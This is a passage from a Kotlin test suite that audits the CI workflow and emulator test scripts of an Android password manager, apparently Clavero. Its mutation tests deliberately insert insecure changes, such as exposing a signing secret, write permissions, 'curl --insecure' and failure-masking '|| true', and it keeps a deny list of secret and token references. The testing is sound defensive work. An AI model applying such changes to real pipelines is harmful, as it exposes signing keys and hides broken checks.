        inOrder("comprueba_las_dos", "abre\n", "abre_con \"\$ajena\" nodo \"\$paquete\" \"\$incorrecta\"", "abre\n", "\"abre_\$primera\"\n", "\"mira_\$primera\"\n", "pulsa \"\$paquete\" \"\$elegir\"", "\"abre_\$segunda\"\n", "\"mira_\$segunda\"\n")
        inOrder("mira_dentro", "pulsa \"\$paquete\" \"\$1\"", "pulsa \"\$paquete\" \"Mostrar\" nodo \"\$paquete\" \"\$2\"")
        inOrder("mira_una", "mira_dentro \"\$UNA\" \"\$TEXTO\"", "baja_hasta empieza \"\$paquete\" \"📎 \$ADJUNTO · \"", "guarda_como ", "trae \"\$RUTA\" \"\$vuelto\"", "cmp -s ")
        inOrder("mira_dos", "espera_ver cualquiera empieza \"\$paquete\" \"\$SEGUNDA\"", "mira_dentro \"\$DOS\" \"\$CLAVE\"")
        inOrder("abre", "adb_ shell am force-stop \"\$paquete\"")

        // The apps are deleted only before the case and at its end, and nothing is installed over anything.
        if (Regex("uninstall").findAll(update).count() != 2 || "adb_ uninstall \"\$app\"" !in body(update, "desde_cero") || "adb_ uninstall \"\$antigua\"" !in body(update, "desinstala_la_antigua")) problems += "subida.sh deletes an app somewhere else"
        for ((name, once) in listOf("desde_cero" to 1, "desinstala_la_antigua" to 1, "instala_al_lado" to 1, "la_30_por_su_cuenta" to 1)) if (Regex("(?m)^ +$name$").findAll(update).count() != once) problems += "subida.sh does $name another number of times"
        if (Regex("adb_ install (\\S+)").findAll(update).map { it.groupValues[1] }.toList() != listOf("\"\$@\"") || Regex("(?m)^ +pon (.*)$").findAll(update).map { it.groupValues[1] }.toList() != listOf("\"\$publicado\"", "\"\$nuevo\"")) problems += "subida.sh installs in another way"
        for (bad in listOf("pm clear \"\$paquete\"", "pm clear \"\$nueva\"", "pm clear \"\$antigua\"", "pm uninstall", "    instala ", "/data/data/\$paquete/files -", "cat \"\$trabajo", "di \"\$(cat", " pull ")) if (bad in update) problems += "subida.sh uses $bad"
        if ("\napaga_teclados\nespera_calma\n" !in update) problems += "subida.sh does not wait for Android to calm down"
        if (!update.trimEnd().endsWith("\nVECES=0\ncaso_d\ndi \"Caso D: bien.\"")) problems += "subida.sh does not run the case"
        // The invented master passwords are only typed, never said.
        if (update.lines().any { l -> ("\$MAESTRA" in l || "\$GUARDADA_MAESTRA" in l || "\$OTRA_MAESTRA" in l || "\$TERCERA_MAESTRA" in l) && listOf("di ", "falla ", "echo ").any { it in l } }) problems += "subida.sh says a password"
        // The 2.1.2 would not make a vault with a weak one, and the case would fail after minutes of CI.
        for (name in listOf("MAESTRA", "OTRA_MAESTRA", "TERCERA_MAESTRA")) {
            val typed = Regex("(?m)^$name=\"([A-Za-z0-9-]+)\"$").find(update)?.groupValues?.get(1)
            if (typed == null || newMasterProblem(typed) != null) problems += "subida.sh: $name is not a master password Clavero takes"
        }
        return problems
    }

    /** Task P.1: with real copies and vaults, subida.py tells «yes» (0), «no» (1) and «it cannot be read» (3) apart. */
    @Test fun theUpdateCheckTellsACopyFromAnother() {
        fun run(vararg args: String): Int {
            val p = ProcessBuilder(listOf("python3", "-I", File(repo, "scripts/emulador/subida.py").path) + args)
                .redirectErrorStream(true).redirectOutput(File("/dev/null")).start()
            assertTrue("it does not end", p.waitFor(60, TimeUnit.SECONDS))
            return p.exitValue()
        }
        fun real(name: String) = File(repo, "app/src/test/resources/seguridad/$name").path
        assertEquals(0, run("autoprueba"))
        assertEquals(0, run("copia", real("backup-2.1.2.sgbak"), real("vault-2.1.2.json")))
        assertEquals(1, run("copia", real("backup-1.1.sgbak"), real("vault-2.1.2.json")))
        assertEquals(1, run("copia", real("backup-2.1.2.sgbak"), real("vault-1.1.json")))
        assertEquals(3, run("copia", real("vault-2.1.2.json"), real("vault-2.1.2.json")))
        assertEquals(3, run("copia", real("backup-2.1.2.sgbak"), real("no-existe.json")))
    }

    @Test fun theEmulatorJobIsManualReadOnlyAndHasItsControls() {
        assertEquals(emptyList<String>(), emulator(yaml))
        val head = yaml.substring(yaml.indexOf("  emulador:\n"))
        fun altered(from: String, to: String): String {
            assertTrue(from, from in head)
            return yaml.replace(head, head.replaceFirst(from, to)).also { assertTrue("the alteration changes the YAML", it != yaml) }
        }
        assertTrue(emulator(altered(" && github.ref != 'refs/heads/main'", "")).isNotEmpty())
        assertTrue(emulator(altered("needs: [build, prueba-abort]", "needs: [firma, prueba-abort]")).isNotEmpty())
        assertTrue(emulator(altered("      contents: read\n", "      contents: write\n")).isNotEmpty())
        assertTrue(emulator(altered("    timeout-minutes: 60\n", "    environment: firma\n    timeout-minutes: 60\n")).isNotEmpty())
        assertTrue(emulator(altered("fa0-10.sh Clavero-prueba-abort.apk", "fa0-10.sh Clavero-prueba-abort.apk || true")).isNotEmpty())
        assertTrue(emulator(altered("arrancar.sh 16k", "arrancar.sh")).isNotEmpty())
        for ((from, to) in listOf("imagen: [4k33, 4k]" to "imagen: [4k]", "imagen: [4k33, 4k]" to "imagen: [4k33]", "fail-fast: false" to "fail-fast: true", "IMAGEN: ${'$'}{{ matrix.imagen }}" to "IMAGEN: 4k")) {
            assertTrue("emulador: $to", emulator(altered(from, to)).any { it.startsWith("emulador without") })
        }
        assertTrue(emulator(altered("arrancar.sh google", "arrancar.sh")).isNotEmpty())
        val campo = head.substring(head.indexOf("  emulador-campo:\n"))
        for ((from, to) in listOf(
            " && github.ref != 'refs/heads/main'" to "",
            "actions/download-artifact@" to "actions/cache@",
            "sonda-google.sh Clavero.apk" to "sonda-google.sh Clavero.apk || true",
            "campo-contrato.sh Clavero-prueba-campo.apk" to "campo-contrato.sh Clavero-prueba-campo.apk || true",
            "campo-gboard.sh Clavero-prueba-campo.apk" to "campo-gboard.sh teclas Clavero-prueba-campo.apk",
            "campo-pantalla.sh Clavero-prueba-campo.apk" to "campo-pantalla.sh Clavero-prueba-campo.apk || true",
            "campo-memoria.sh Clavero-prueba-campo.apk" to "campo-memoria.sh Clavero-prueba-campo.apk || true",
            "        if: ${'$'}{{ !cancelled() && " to "        if: ${'$'}{{ failure() && ",
            "      - name: The password field with a keyboard" to "      - name: The password field with a keyboard\n        if: false #",
            "needs: [build, prueba-campo]" to "needs: [build]",
            "name: Clavero-prueba-campo\n" to "name: Clavero-apk-publicado\n",
        )) {
            assertTrue(from, from in campo)
            assertTrue("emulador-campo: $to", emulator(yaml.replace(campo, campo.replaceFirst(from, to))).isNotEmpty())
        }
        val canario = yaml.substring(yaml.indexOf("  emulador-canario:\n"))
        for ((from, to) in listOf(
            " && github.ref != 'refs/heads/main'" to "",
            "canario.sh Clavero-canario.apk 5" to "canario.sh Clavero-canario.apk 5 || true",
            "canario.sh Clavero-canario.apk 5" to "canario.sh Clavero-canario.apk",
            "imagen: [4k33, 4k]" to "imagen: [4k]",
            "needs: [canario]" to "needs: [canario, build]",
            "actions/download-artifact@" to "actions/upload-artifact@",
        )) {
            assertTrue(from, from in canario)
            assertTrue("emulador-canario: $to", emulator(yaml.replace(canario, canario.replaceFirst(from, to))).isNotEmpty())
        }
        val subida = yaml.substring(yaml.indexOf("  emulador-subida:\n"), yaml.indexOf("  emulador-campo:\n"))
        for ((from, to) in listOf(
            " && github.ref != 'refs/heads/main'" to "",
            "      contents: read\n" to "      contents: write\n",
            "    timeout-minutes: " to "    environment: firma\n    timeout-minutes: ",
            "        run: bash scripts/emulador/apk-2.1.2.sh" to "        env:\n          CLAVE: \${{ secrets.CLAVE }}\n        run: bash scripts/emulador/apk-2.1.2.sh",
            "needs: [build]" to "needs: [firma]",
            "Clavero.apk" to "Clavero.apk || true",
            "name: Clavero-apk-prueba\n" to "name: Clavero-apk\n",
        )) {
            assertTrue(from, from in subida)
            assertTrue("emulador-subida: $to", emulator(yaml.replace(subida, subida.replaceFirst(from, to))).isNotEmpty())
        }
        val copias = yaml.substring(yaml.indexOf("  copias-2x:\n"), yaml.indexOf("  emulador-campo:\n"))
        for ((from, to) in listOf(
            " && github.ref != 'refs/heads/main'" to "",
            " && inputs.copias_2x" to "",
            "    runs-on: ubuntu-latest\n" to "    needs: [firma]\n    runs-on: ubuntu-latest\n",
            "      contents: read\n" to "      contents: write\n",
            "    timeout-minutes: " to "    environment: firma\n    timeout-minutes: ",
            "          VERSION: " to "          CLAVE: \${{ secrets.CLAVE }}\n          VERSION: ",
            "          - { copia: 2.1.2-android13, version: 2.1.2, imagen: aosp33, rota: rota }\n" to "",
            "imagen: aosp33, rota: rota" to "imagen: aosp33, rota: \"\"",
            "imagen: aosp33, rota: rota" to "imagen: aosp, rota: rota",
            "          ROTA: " to "          OTRA: ",
            "fail-fast: false" to "fail-fast: true",
            "arrancar.sh \"\$IMAGEN\"" to "arrancar.sh google",
            "copias-2x.sh \"\$VERSION\" . \"\$ROTA\"" to "copias-2x.sh \"\$VERSION\" . \"\$ROTA\" || true",
            "copias-2x.sh \"\$VERSION\" . \"\$ROTA\"" to "copias-2x.sh \${{ matrix.version }} . \"\$ROTA\"",
            "            apk-\${{ matrix.copia }}.sgbak.sha256\n" to "            apk-\${{ matrix.copia }}.sgbak.sha256\n            \${{ runner.temp }}/emulador\n",
            "if-no-files-found: error" to "if-no-files-found: ignore",
            "retention-days: 3" to "retention-days: 35",
            "      - uses: actions/upload-artifact@" to "      - if: failure()\n        uses: actions/upload-artifact@",
        )) {
            assertTrue(from, from in copias)
            assertTrue("copias-2x: $to", emulator(yaml.replace(copias, copias.replaceFirst(from, to))).isNotEmpty())
        }
        assertTrue(emulator(altered("    needs: [build]\n", "    needs: [firma]\n")).isNotEmpty())
        assertTrue(emulator(altered("actions/download-artifact@", "someone/android-emulator-runner@")).isNotEmpty())

        val dir = File(repo, "scripts/emulador")
        val scripts = dir.listFiles { f -> f.isFile }!!.associate { it.name to it.readText() }
        assertEquals(setOf("alineacion.sh", "apk-2.1.2.sh", "arrancar.sh", "campo-contrato.sh", "campo-gboard.sh", "campo-memoria.sh", "campo-pantalla.sh", "campo.sh", "canario.sh", "comun.sh", "copias-2x.sh", "emulador.py", "esperar.sh", "fa0-08.sh", "fa0-10.sh", "pila.sh", "sonda-google.sh", "subida.py", "subida.sh"), scripts.keys)
        assertEquals(emptyList<String>(), emulatorScripts(scripts))
        fun without(name: String, from: String, to: String) =
            scripts + (name to scripts.getValue(name).also { assertTrue(from, from in it) }.replace(from, to))
        assertTrue(emulatorScripts(without("fa0-10.sh", "for n in 1 2 3; do", "for n in 1; do")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", " cobertura claves-java\"", "\"")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "controles portapapeles ", "controles ")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", " pila cobertura ", " cobertura ")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "<<< \"\$listado\" || falla", "<<< \"\$listado\" || di")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "echo \"::warning::El canario", "true \"El canario")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "    (set -e; una)\n    acaba=\$?", "    una && acaba=0 || acaba=1")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "rojas+=\" \$n\"; continue; fi", "rojas+=\" \$n\"; fi")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "|| falla \"Falta el volcado", "|| di \"Falta el volcado")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "echo \"::warning::El canario da MAL", "true \"El canario da MAL")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "[ -z \"\$rojas\" ] || falla", "[ -z \"\$rojas\" ] || di")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "quien=\"\$(quien_esta)\"; fi", "true; fi")).isNotEmpty())
        assertTrue(emulatorScripts(without("canario.sh", "[ -z \"\$restos\" ] || falla", "[ -z \"\$restos\" ] || di")).isNotEmpty())
        assertTrue(emulatorScripts(without("pila.sh", "[ -z \"\$mal\" ] || falla", "[ -z \"\$mal\" ] || di")).isNotEmpty())
        assertTrue(emulatorScripts(without("pila.sh", " NewByteArray)", ")")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-10.sh", "\$'\\nsalida 0' ] || falla \"\$que: \$(grep -x -E 'Sin sitio", "\$'\\nsalida 0' ] || di \"\$que: \$(grep -x -E 'Sin sitio")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-10.sh", "\n[ \"\$salida\" = \"\$bien\"", "\ntrue || [ \"\$salida\" = \"\$bien\"")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-10.sh", "    pulsa \"\$1\" \"\$2\"\n", "    toca \"\$2\"\n")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-10.sh", "falla \"Control \$n: «no encontrado»", "di \"Control \$n: «no encontrado»")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-08.sh", "instala \"\$sin\"", "true \"\$sin\"")).isNotEmpty())
        assertTrue(emulatorScripts(without("esperar.sh", "echo \"Emulador listo.\"", "adb_ logcat -d")).isNotEmpty())
        // Z2-1: another line of logcat, and that one without its process or without its closed list.
        val marcos = detectors.single { it.startsWith("marcos_del_nucleo()") }
        for ((from, to) in listOf(" --pid=\$1" to "", "[[ \"\$m\" =~ ^[0-9]+\\ [0-9]+\$ ]] || falla" to "true || falla", "awk '" to "cat; awk '")) {
            assertTrue(from, from in marcos)
            assertTrue(from, emulatorScripts(without("comun.sh", marcos, marcos.replace(from, to))).any { "uses logcat" in it })
        }
        assertTrue(emulatorScripts(scripts + ("comun.sh" to scripts.getValue("comun.sh") + marcos.replace("() {", "_otra() {") + "\n")).isNotEmpty())
        // R65-6: whole lines of the log never leave, not even those of InputDispatcher alone; nor without the closed list; and only one call.
        val porQue = "por_que_se_perdio() { local m; m=\"\$(adb_ shell \"logcat -d -v time -s InputDispatcher | grep -a Dropp | tail -n 3\" 2> /dev/null | tr -d '\\r' | cut -c1-200 | paste -s -d '|' -)\" || m=\"\"; echo \"\${m:-Android no dice que lo haya descartado}\"; }\n"
        assertTrue(emulatorScripts(without("fa0-10.sh", "\npulsa() {", "\n${porQue}pulsa() {")).any { it == "fa0-10.sh uses logcat" })
        val motivos = detectors.single { it.startsWith("motivos_del_toque()") }
        for ((from, to) in listOf("(\\ [0-9]+){7}" to ".*", "awk -v" to "tee /dev/stderr | awk -v", "print t+0" to "print")) {
            assertTrue(from, from in motivos)
            assertTrue(from, emulatorScripts(without("comun.sh", motivos, motivos.replace(from, to))).any { "uses logcat" in it })
        }
        for (more in listOf("fa0-08.sh", "fa0-10.sh")) {
            assertTrue(more, emulatorScripts(scripts + (more to scripts.getValue(more) + "\nmotivos_del_toque 9\n")).any { "not called once" in it })
        }
        assertTrue(emulatorScripts(without("fa0-10.sh", "[ \"\$mas\" -ge 20 ] || falla", "true || falla")).isNotEmpty())
        assertTrue(emulatorScripts(without("comun.sh", "    sleep 20\n", "")).isNotEmpty())
        assertTrue(emulatorScripts(without("comun.sh", "grep -a -c 'Fatal signal", "grep -a 'Fatal signal")).isNotEmpty())
        assertTrue(emulatorScripts(without("comun.sh", "[ \"\$n\" = \"\$5\" ] || falla", "true || falla")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-10.sh", "\"PROVOCAR_TRAMPA 4\"", "")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-08.sh", "adb_ shell kill -ABRT \"\$pid\"\n", "")).isNotEmpty())
        for (d in detectors) {
            val name = d.substringBefore("()")
            assertTrue(name, emulatorScripts(without("comun.sh", d, "$name() { echo 0; }")).isNotEmpty())
            assertTrue("$name twice", emulatorScripts(scripts + ("comun.sh" to scripts.getValue("comun.sh") + "$name() { echo 0; }\n")).isNotEmpty())
        }
        for ((from, to) in listOf(
            "for modo in no yes; do" to "for modo in yes; do",
            "for modo in no yes; do" to "for modo in no; do",
            "    espera_texto \"\$no_carga\" ||" to "true ||",
            "= \"Night mode: \$modo\" ] || falla" to "= \"Night mode: \$modo\" ] || di",
            "    adb_ shell am force-stop \"\$paquete\"\n" to "",
        )) assertTrue(from, emulatorScripts(without("fa0-08.sh", from, to)).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-08.sh", "detectores_ven \"Control\"", "true \"Control\"")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-10.sh", "detectores_ven \"Control \$n\"", "true \"Control \$n\"")).isNotEmpty())
        assertTrue(emulatorScripts(without("comun.sh", "falla \"\$1: el detector de tombstones no ve el que hay", "di \"\$1: el detector de tombstones no ve el que hay")).isNotEmpty())
        assertTrue(emulatorScripts(without("fa0-10.sh", "= \"x86_64: [status=speed]\" ]", "= \"\$estado\" ]")).isNotEmpty())
        assertTrue(emulatorScripts(without("comun.sh", "[ \"\$huella\" = \"\$HUELLA_DE_PRUEBA\" ] || falla", "true || falla")).isNotEmpty())
        assertTrue(emulatorScripts(without("sonda-google.sh", "falla \"Control: ", "di \"Control: ")).isNotEmpty())
        for ((from, to) in listOf(
            "[ \"\$antes\" = 0 ] || control_roto" to "true || control_roto",
            "if [ \"\$(nodos_de \"\$selector\")\" != 0 ]; then" to "if false; then",
            "[ -z \"\$sin_primera\" ] || falla" to "[ -z \"\$sin_primera\" ] || di",
        )) assertTrue(from, emulatorScripts(without("sonda-google.sh", from, to)).isNotEmpty())
        assertTrue(emulatorScripts(without("sonda-google.sh", "[ -z \"\$faltan\" ] || falla", "true || falla")).isNotEmpty())
        // Task P.1 and R28-3: the checks of the published APK and the case itself.
        assertTrue(emulatorScripts(without("apk-2.1.2.sh", "sha256sum --check --status", "true")).isNotEmpty())
        assertTrue(emulatorScripts(without("apk-2.1.2.sh", "curl ", "curl --insecure ")).isNotEmpty())
        assertTrue(emulatorScripts(without("subida.sh", "\nMAESTRA=\"kaluvo", "\nMAESTRA=\"a a")).isNotEmpty())
        // M-1 of its review: what empties the gate without taking its texts away.
        for ((from, to) in listOf(
            "sale=\"\$(sub copia \"\$copia\" \"\$2\" 2>&1)\" || aqui_falla \"\$sale\"" to "sale=\"\$(sub copia \"\$copia\" \"\$2\" 2>&1)\" || true",
            "[ \"\$PRIMERA\" = \"\$PRIMERA_ANTIGUA\" ] || aqui_falla" to "[ \"\$PRIMERA\" = \"\$PRIMERA_ANTIGUA\" ] || di",
            "cmp -s \"\$original\" \"\$vuelto\" || aqui_falla" to "cmp -s \"\$original\" \"\$vuelto\" || di",
            "&& cmp -s \"\$boveda_dos\" \"\$copia\" || aqui_falla" to "|| aqui_falla",
            "\nmira() {\n" to "\nmira() {\n    return 0\n",
            "    pantalla_sin_avisos || return 2\n" to "    pantalla || return 2\n",
            "aqui_falla \"Clavero no responde, según Android\"" to "true",
            "[ \"\$AVISOS\" -le 5 ] || aqui_falla" to "true || aqui_falla",
            "    con_foco \"\$1\" || aqui_falla" to "    con_foco \"\$1\" || true || aqui_falla",
            "[ \"\$vez\" != 3 ] || aqui_falla" to "true || aqui_falla",
            "    cierra_teclado\n    if maestras_distintas" to "    if maestras_distintas",
            "    if maestras_distintas; then aqui_falla" to "    if false; then aqui_falla",
            "apaga_teclados\nespera_calma\n" to "apaga_teclados\n",
            " && [ \"\${alli%% *}\" = \"\${aqui%% *}\" ] || aqui_falla" to " || aqui_falla",
            "\ncomprobar_apk \"\$nuevo\" \"\$nueva\"\n" to "\n",
            "\ncaso_d\n" to "\nexit 0\ncaso_d\n",
            "\ncaso_d\n" to "\ncaso_d || true\n",
            "trap borra EXIT" to "trap 'borra; exit 0' EXIT",
            "\ndi \"Caso D: bien.\"" to "\ncat \"\$trabajo/ui.xml\"\ndi \"Caso D: bien.\"",
            "\ncaso_d() {\n" to "\nmira() { return 0; }\ncaso_d() {\n",
            "    pon \"\$nuevo\"\n" to "    adb_ install -r \"\$nuevo\"\n",
            "    instala_al_lado\n" to "    desinstala_la_antigua\n    instala_al_lado\n",
            "    desinstala_la_antigua\n" to "",
            "    exporta \"\$COPIA_DOS\"\n" to "",
            "\"\$importar_nueva\" \"\$COPIA_DOS\"" to "\"\$importar\" \"\$COPIA_DOS\"",
            "    comprueba_las_dos una " to "    true ",
            "    abre\n    \"abre_\$primera\"" to "    \"abre_\$primera\"",
            "    abre_con \"\$ajena\"" to "    true \"\$ajena\"",
            "    \"mira_\$segunda\"\n" to "",
            "    pulsa \"\$paquete\" \"Mostrar\" nodo" to "    true nodo",
            "\nespera_ver() {\n" to "\nespera_ver() {\n    return 0\n",
            "\npulsa() {\n" to "\npulsa() {\n    return 0\n",
            "\"*.sgbak\" \"Vuelto-*.txt\"" to "\"*.sgbak\"",
            "|| aqui_falla \"siguen ahí archivos" to "|| di \"siguen ahí archivos",
            "    la_30_por_su_cuenta\n" to "",
            "    comprueba_una_copia\n" to "",
            " \"4 entradas\" " to " ",
            "    crea_otra \"\$TERCERA\"" to "    true \"\$TERCERA\"",
            "    copia_igual \"\$COPIA_TRES\"" to "    true \"\$COPIA_TRES\"",
            "    abre\n    abre_tres\n" to "    abre_tres\n",
            "    importa \"\$importar_nueva\" \"\$COPIA_TRES\"" to "    true \"\$importar_nueva\" \"\$COPIA_TRES\"",
            "    elige_carpeta\n" to "",
            "\"\$boveda_tres\" \"\$CARPETA\"\n" to "\"\$boveda_tres\"\n",
            "then aqui_falla \"la copia no está en la carpeta" to "then di \"la copia no está en la carpeta",
            "    espera_ver cualquiera empieza \"\$paquete\" \"\$SEGUNDA\"\n" to "",
            "    baja_hasta empieza \"\$paquete\" \"📎 \$ADJUNTO · \"\n" to "",
            "|| aqui_falla \"hay una copia de antes" to "|| di \"hay una copia de antes",
        )) assertTrue("subida.sh: $to", emulatorScripts(without("subida.sh", from, to)).isNotEmpty())
        for ((from, to) in listOf(
            "suma_bien \"\$publicado\" || falla" to "suma_bien \"\$publicado\" || di",
            "[ \"\$huella\" = \"\$HUELLA_ANTIGUA_DE_SUBIDA\" ] || falla" to "true || falla",
            OLD_UPLOAD_CERT to "45621DA96189D23D3E6B25D16A24854F562EC99BD1A001255F21187CD77989D8",
            "<<< \"\$ficha\" || falla" to "<<< \"\$ficha\" || di",
            "<<< \"\$control\" || falla" to "<<< \"\$control\" || di",
            "    || falla \"No se ha podido descargar" to "    || di \"No se ha podido descargar",
            "then falla \"Control: la suma" to "then di \"Control: la suma",
        )) assertTrue("apk-2.1.2.sh: $to", emulatorScripts(without("apk-2.1.2.sh", from, to)).isNotEmpty())
        for ((from, to) in listOf(
            "        if py volcado \"\$trabajo/ui.xml\" > /dev/null 2>&1; then return 0; fi" to "        return 0",
            "[A-Za-z]+(Exception|Error)\\b' <<< " to ".*' <<< ",
        )) assertTrue(from, emulatorScripts(without("comun.sh", from, to)).isNotEmpty())
        assertTrue(emulatorScripts(without("campo.sh", "if [ \"\$leidas\" = 0 ]; then motivo=", "if false; then motivo=")).isNotEmpty())
        for ((from, to) in listOf(
            "|| falla \"Control: el campo de hoy no deja leer" to "|| di \"Control: el campo de hoy no deja leer",
            "for vez in 1 2 3; do" to "for vez in 1; do",
            "\ncuenta_fallos \"El contrato no se cumple" to "\ndi \"El contrato no se cumple",
            "-ge \"\$minimo\" ] || fallo \"El control\"" to "-ge 0 ] || fallo \"El control\"",
            "casos=(borde antigua)" to "casos=(antigua borde)",
            "juzga() { local se_apunta=\"\"; " to "juzga() { ",
            "juzga \"\$nombre\" \"tras perder el foco no vuelve" to "apunta \"\$nombre\" \"tras perder el foco no vuelve",
            "    di_estado \"\$1\"\n    pantalla_dice vacia" to "    pantalla_dice vacia",
            "if [ \"\$caso\" = borde ]; then se_apunta=\"\"; fi" to "true",
            "then callada=1; fi" to "then callada=\"\"; fi",
            "    se_apunta=\"\" variante=\"\"\n" to "    variante=\"\"\n",
            "&& [ \"\$dicho\" = 0 ]; then sin_verlo" to "; then sin_verlo",
            "&& [ \"\$dicho\" = 1 ]; do" to "; do",
            "\"\$sin_verlo\" -ge 2" to "\"\$sin_verlo\" -ge 1",
            "then sigue_ahi=1; break; fi" to "then break; fi",
            "    asoma_el_teclado \"\$campo\" || return 1\n" to "",
            "\"tiene el foco\"*) juzga " to "\"tiene el foco\"*) apunta ",
            "[ \"\${por_la_causa[antigua]}\" -ge" to "[ \"\${con_perdida[antigua]}\" -ge",
            "echo \"Controles: bien.\"" to "true",
            "\ncomienza \"\$apk\"\n" to "\ncat \"\$trabajo/resumen.txt\"\n",
        )) assertTrue(from, emulatorScripts(without("campo-contrato.sh", from, to)).isNotEmpty())
        for ((from, to) in listOf(
            "py autoprueba" to "cat \"\$trabajo/resumen.txt\"",
            "\n    autoprueba_de_dato\n" to "\n",
            "\n    autoprueba_de_lo_comun\n" to "\n",
            "pon_teclado \"\$paquete\" \"\$ESPERA_TECLADO\"" to "adb_ shell ime enable \"\$teclado\"",
            "    falla \"\$1: fallos distintos" to "    di \"\$1: fallos distintos",
        )) assertTrue(from, emulatorScripts(without("campo.sh", from, to)).isNotEmpty())
        for ((from, to) in listOf(
            "\n    control_b4\n" to "\n    copias_buenas=(\"\${COPIAS[@]}\")\n",
            "for vez in 1 2 3; do" to "for vez in 1; do",
            "[ \"\$dicho\" = prueba ] || fallo" to "true || fallo",
            "**VUELVE AL DIRECTOR (R16-15):**" to "Nota:",
            "\ncuenta_fallos " to "\ntrue ",
        )) assertTrue(from, emulatorScripts(without("campo-gboard.sh", from, to)).isNotEmpty())
        for ((from, to) in listOf(
            "for vez in 1 2 3; do\n    b8_nodo" to "for vez in 1; do\n    b8_nodo",
            "[ \"\$malos\" -eq 0 ] || fallo" to "true || fallo",
            "[ \"\$nuevas\" = 0 ] || fallo" to "true || fallo",
            "nuevas_sesiones \"De control\" ControlActivity ||" to "nuevas_sesiones \"Buscar\" PruebaCampoActivity ||",
            "-le 16000 ] || fallo" to "-le 16000 ] || di",
            "llega ordena \$n || { fallo" to "ordena \$n || { true",
            "\n        if oye \"De Android\"; then\n" to "\n        if true; then\n",
            "\ncon_talkback\n" to "\n",
            "sdk | tr -d '\\r')\" = 33 ]" to "sdk | tr -d '\\r')\" != 1 ]",
            "enfocable nombre pegar poner\"\n" to "enfocable pegar poner\"\n",
            "[ \"\$dicho\" = \"\$5\" ] || fallo" to "true || fallo",
            "\nmira_cierres\n" to "\n",
            "\ncuenta_fallos " to "\ntrue ",
        )) assertTrue(from, emulatorScripts(without("campo-pantalla.sh", from, to)).isNotEmpty())
        for ((from, to) in listOf(
            "for vez in 1 2 3; do\n    mide_memoria" to "for vez in 1; do\n    mide_memoria",
            "\n    estrena\n" to "\n",
            "[ \"\$trozo\" -lt 8 ] || fallo" to "[ \"\$trozo\" -lt 25 ] || fallo",
            "[ \"\$veces\" -ge 1 ] || fallo" to "true || fallo",
            "else pide basura && " to "else true && ",
            "\n    ya_hay_basura=1\n" to "\n",
            "            mide \"\$campo\" \"bien=\$patron\"\n" to "            mide \"\$campo\" \"bien=\$patron\"\n            mide \"\$campo\" \"bien=\$patron\"\n",
            "\ncuenta_fallos " to "\ntrue ",
        )) assertTrue(from, emulatorScripts(without("campo-memoria.sh", from, to)).isNotEmpty())
        // The counter's patterns are the ones the harness writes (InformeDeCierreTest fixes the same bytes).
        val python = scripts.getValue("emulador.py")
        for (sitio in 1..2) {
            val patron = (0 until 16).joinToString("") { i -> "%02x".format(((i * 59 + 17 + sitio * 31) and 0xFF) xor 0xA5) }
            assertTrue("pattern $sitio", "bytes.fromhex(\"$patron\")" in python)
        }
        assertTrue("0xAE7530FFBA410CCB" in python)
    }

    @Test fun everyActionIsPinnedToACommit() = assertEquals(emptyList<String>(), pinning(yaml))

    @Test fun noPullRequestTargetAndReadOnlyByDefault() = assertEquals(emptyList<String>(), readOnly(yaml))

    private val workflows = File(repo, ".github/workflows").listFiles { f -> f.isFile }!!.associate { it.name to it.readText() }

    /**
     * RA-1 (branch review of part 1 of 3.0; R14-21): a workflow that is not build-apk.yml keeps its general rules (pinned
     * actions, read-only, no credentials left by the checkout) and has no secret, environment, cache or artifact, and
     * nothing that hides a failure.
     */
    private fun otherWorkflow(y: String): List<String> {
        val code = lines(y).map { it.second }
        val bad = listOf(
            "secrets.", "secrets[", "github.token", "GITHUB_TOKEN", "environment:", "cache", "artifact", "continue-on-error", "|| true", "set +e", "if:", "pull_request",
        )
        return pinning(y) + readOnly(y, writer = null) + checkouts(y) + bad.filter { b -> code.any { b in it } }
    }

    /** B-6 of the review of P.5: the only commands of those jobs that may fail, and why it does not matter. */
    private val forgiven = listOf(
        // The tag of the oracle: copiar-oraculo.sh, right after, stops without it.
        "git fetch --no-tags origin tag v2.1.2 2> /dev/null || true",
    )

    /** RA-9: no continue-on-error and no other shell by default, anywhere in the jobs firma needs (the lines of the others are fixed, [signingJobs]) or for the whole workflow. */
    private fun hiddenFailures(y: String): List<String> = lines(y).filter { (job, l) ->
        (job == null || job in listOf("build", "nucleo", "misma-so", "miri", "jvm-check")) &&
            ("continue-on-error" in l || "defaults" in l || Regex("""^\s*(- )?["']?(if|shell)["']?\s*:""").containsMatchIn(l) || Regex("""\bset\s+(-\S+\s+)*\+|(?<![&>])&(?!&)(?=\s|;|$)""").containsMatchIn(l) || Regex("""\|\|\s*(true|:|exit 0|echo)(\s|$|\))|\bset \+e|;\s*(true|:)\s*$""").containsMatchIn(l) && l.trim() !in forgiven)
    }.map { (job, l) -> "$job: ${l.trim()}" } + listOf("build", "nucleo", "misma-so", "miri", "jvm-check").flatMap { job -> steps(y, job).flatMap { hiddenByAPipe(it) }.map { "$job: $it" } }

    /** RP5-5 of the repaso of P.5: the pipes whose first command may fail with no one knowing, because something after sees it. */
    private val forgivenPipes = listOf(
        // The next line compares it with the three.
        "abis=\"\$(ls \"\$RUNNER_TEMP/so/lib\" | sort | tr '\\n' ' ')\"",
        // The APK was copied in the line before, and the sum that travels is read out of this file.
